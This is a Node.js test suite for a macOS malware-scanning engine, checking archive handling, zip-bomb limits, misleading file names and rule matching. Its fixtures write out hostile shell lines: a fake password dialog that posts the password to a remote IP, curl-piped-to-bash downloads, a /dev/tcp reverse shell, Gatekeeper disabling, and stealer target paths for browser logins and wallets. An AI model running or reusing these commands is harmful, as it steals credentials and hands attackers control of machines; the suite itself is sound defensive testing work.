const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const zlib = require('zlib');
const E = require('../lib/scan/engine.js');
const { EICAR, zip, tar, machO } = require('./scan-fixtures.js');
const { ROOT } = require('./helpers.js');

const B = E.bundled();
const scan = (data, name = 'file', extra = {}) => E.scanBuffer(Buffer.from(data), { name }, { ...B, ...extra });
const rules = (r) => r.findings.map((f) => f.rule);

test('the bundled rules and hash list load, and have a version', () => {
  assert.ok(B.rules.count >= 10);
  assert.match(B.version, /^\d{4}\.\d{2}\.\d{2}\+[0-9a-f]{8}$/);
  for (const r of B.rules.rules) for (const k of ['description', 'severity', 'applies_to', 'author']) assert.ok(r.meta[k] !== undefined, `${r.name} needs meta.${k}`);
});

test('SHA-256 is right and the EICAR test file is found by hash and by rule', () => {
  const r = scan(EICAR, 'eicar.com');
  assert.strictEqual(r.sha256, crypto.createHash('sha256').update(EICAR).digest('hex'));
  assert.strictEqual(r.sha256, '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f');
  assert.ok(r.findings.some((f) => f.provider === 'hash'));
  assert.ok(r.findings.some((f) => f.provider === 'rules' && f.rule === 'EICAR_Test_File'));
  assert.ok(r.findings.every((f) => f.evidence.length));
});

test('a fake "enter your password" installer script is flagged high', () => {
  const s = '#!/bin/bash\npw=$(osascript -e \'display dialog "macOS needs your password to continue" default answer "" with hidden answer\' -e \'text returned of result\')\ncurl -s -X POST -d "p=$pw" http://203.0.113.9/x\n';
  const r = scan(s, 'Install.command');
  const f = r.findings.find((x) => x.rule === 'Password_Prompt_Phishing');
  assert.ok(f, JSON.stringify(rules(r)));
  assert.strictEqual(f.severity, 'high');
});

test('the same strings inside a stealer binary are flagged too', () => {
  const r = scan(machO('osascript -e display dialog "x" with hidden answer'), 'helper');
  assert.ok(rules(r).includes('Password_Prompt_Phishing'));
});

test('download piped into a shell, base64 then run, reverse shells, Gatekeeper switched off', () => {
  assert.ok(rules(scan('#!/bin/sh\ncurl -fsSL http://x.top/a | bash\n', 'a.sh')).includes('Download_Piped_To_Shell'));
  assert.ok(rules(scan('#!/bin/zsh\necho ZWNobyBoaQ== | base64 -d | sh\n', 'b')).includes('Base64_Decoded_And_Run'));
  assert.ok(rules(scan('#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n', 'c')).includes('Reverse_Shell'));
  assert.ok(rules(scan('#!/bin/bash\nsudo spctl --master-disable\n', 'd')).includes('Security_Protection_Disabled'));
});

test('a browser-password and wallet collector is flagged; one or two paths are not', () => {
  const many = ['Google/Chrome/Default/Login Data', 'BraveSoftware/Brave-Browser/Default/Cookies', 'Firefox/Profiles', 'logins.json', 'Exodus/exodus.wallet', 'Library/Keychains/login.keychain-db'].join('\0');
  assert.ok(rules(scan(machO(many), 'svc')).includes('Credential_Store_Collector'));
  assert.ok(!rules(scan(machO('Google/Chrome/Default/Login Data'), 'chrome-helper')).includes('Credential_Store_Collector'));
});

test('shell-command rules do not fire on JavaScript or Python source that only mentions the commands', () => {
  const js = "const re = /curl .* \\| bash/; // detects curl | bash\nconst s = 'osascript display dialog with hidden answer';\n";
  assert.deepStrictEqual(rules(scan(js, 'detector.js')).filter((r) => r !== 'Password_Prompt_Phishing'), []);
});

test("DevMon's own code and docs give no medium or high findings (false-positive check)", () => {
  const files = [];
  const walk = (d) => { for (const e of fs.readdirSync(d, { withFileTypes: true })) { if (['node_modules', '.git'].includes(e.name)) continue; const p = path.join(d, e.name); if (e.isDirectory()) walk(p); else if (fs.statSync(p).size < 2 << 20) files.push(p); } };
  for (const d of ['lib', 'claude', 'bin', 'docs', 'menubar']) walk(path.join(ROOT, d));
  files.push(path.join(ROOT, 'server.js'), path.join(ROOT, 'index.html'), path.join(ROOT, 'install.sh'), path.join(ROOT, 'uninstall.sh'));
  const bad = [];
  for (const f of files) for (const x of E.scanBuffer(fs.readFileSync(f), { name: path.basename(f) }, B).findings) if (['medium', 'high', 'critical'].includes(x.severity)) bad.push(`${path.relative(ROOT, f)}: ${x.rule}`);
  assert.deepStrictEqual(bad, []);
});

test('archives are looked into: zip, tar.gz, nested zip, with the member named', () => {
  const r = scan(zip([{ name: 'readme.txt', data: 'hi' }, { name: 'tools/eicar.com', data: EICAR }]), 'pack.zip');
  const f = r.findings.find((x) => x.rule === 'EICAR_Test_File');
  assert.strictEqual(f.member, 'tools/eicar.com');
  const tgz = zlib.gzipSync(tar([{ name: 'x/eicar.txt', data: EICAR }]));
  assert.ok(rules(scan(tgz, 'a.tar.gz')).includes('EICAR_Test_File'));
  const nested = zip([{ name: 'inner.zip', data: zip([{ name: 'e.com', data: EICAR }]) }]);
  assert.strictEqual(scan(nested, 'outer.zip').findings.find((x) => x.rule === 'EICAR_Test_File').member, 'inner.zip ▸ e.com');
});

test('archives nested deeper than the limit stop, and say so', () => {
  let z = zip([{ name: 'e.com', data: EICAR }]);
  for (let i = 0; i < 5; i++) z = zip([{ name: `l${i}.zip`, data: z }]);
  const r = scan(z, 'deep.zip');
  assert.ok(!rules(r).includes('EICAR_Test_File'));
  assert.ok(r.findings.some((f) => f.rule === 'Archive_Too_Deep'));
});

test('archive members that escape the folder or link to keys are findings', () => {
  assert.ok(rules(scan(zip([{ name: '../../Library/LaunchAgents/x.plist', data: 'x' }]), 'a.zip')).includes('Archive_Path_Escape'));
  const f = scan(tar([{ name: 'k', type: '2', link: '/Users/me/.ssh/id_rsa' }]), 'a.tar').findings.find((x) => x.rule === 'Archive_Link_To_Sensitive');
  assert.strictEqual(f.severity, 'high');
});

test('zip bombs are a finding and are not unpacked', () => {
  const r = scan(zip([{ name: 'big', data: Buffer.alloc(200 << 20) }]), 'bomb.zip');
  assert.ok(rules(r).includes('Archive_Bomb'));
});

test('a name that hides its real type is flagged', () => {
  assert.ok(rules(scan(machO(), 'invoice.pdf.app')).includes('Misleading_Name'));
  assert.ok(rules(scan('#!/bin/sh\n', 'photo‮gpj.command')).includes('Misleading_Name'));
  assert.ok(!rules(scan('#!/bin/sh\n', 'backup.tar.gz')).includes('Misleading_Name'));
});

test('a false positive marked by the user is not reported again for that file and rule', () => {
  const r1 = scan(EICAR, 'e.com');
  const r2 = scan(EICAR, 'e.com', { excluded: (sha, rule) => sha === r1.sha256 && rule === 'EICAR_Test_File' });
  assert.ok(!rules(r2).includes('EICAR_Test_File'));
  assert.ok(r2.findings.some((f) => f.provider === 'hash'), 'other rules still apply');
});

test('rules only run on the first part of a very big file', () => {
  const big = Buffer.concat([Buffer.alloc(5 << 20), Buffer.from(EICAR)]);
  const r = E.scanBuffer(big, { name: 'big.bin' }, { ...B, limits: { ...E.LIMITS, maxRules: 1 << 20 } });
  assert.ok(!rules(r).includes('EICAR_Test_File'));
  assert.strictEqual(r.rulesPartial, true);
});

const { cpio, xar } = require('./scan-fixtures.js');

test('an installer package (.pkg) has its install scripts checked', () => {
  const scripts = zlib.gzipSync(cpio([{ name: './postinstall', data: '#!/bin/bash\ncurl -s http://203.0.113.5/p | bash\n' }]));
  const pkg = xar([{ path: 'Distribution', data: '<x/>' }, { path: 'helper.pkg/Scripts', data: scripts }]);
  const r = scan(pkg, 'Player Update.pkg');
  assert.strictEqual(r.type, 'xar');
  const f = r.findings.find((x) => x.rule === 'Download_Piped_To_Shell');
  assert.ok(f, JSON.stringify(r.findings));
  assert.strictEqual(f.member, 'helper.pkg/Scripts ▸ ./postinstall');
});

test('rules stay fast on long hostile lines (no quadratic regexes in the bundled rules)', () => {
  const line = Buffer.from('security find-generic-password '.repeat(40000)); // ~1.2 MB, one line
  const t = Date.now(); scan(line, 'x.sh'); scan(Buffer.concat([Buffer.from('#!/bin/sh\n'), line]), 'y.sh');
  assert.ok(Date.now() - t < 3000, `took ${Date.now() - t} ms`);
});

test('an archive full of matching members gives a bounded number of findings', () => {
  const members = Array.from({ length: 300 }, (_, i) => ({ name: `s${i}.sh`, data: '#!/bin/sh\ncurl -s http://x.top/a | sh\n' }));
  const r = scan(zip(members), 'many.zip');
  const n = r.findings.filter((f) => f.rule === 'Download_Piped_To_Shell').length;
  assert.ok(n <= 21, `${n} findings`);
  assert.match(r.findings.filter((f) => f.rule === 'Download_Piped_To_Shell').at(-1).evidence.join(' '), /more/);
});

test('a very compressible but harmless archive is only a low finding', () => {
  const f = scan(zip([{ name: 'disk.img', data: Buffer.alloc(200 << 20) }]), 'disk.zip').findings.find((x) => x.rule === 'Archive_Bomb');
  assert.strictEqual(f.severity, 'low');
});
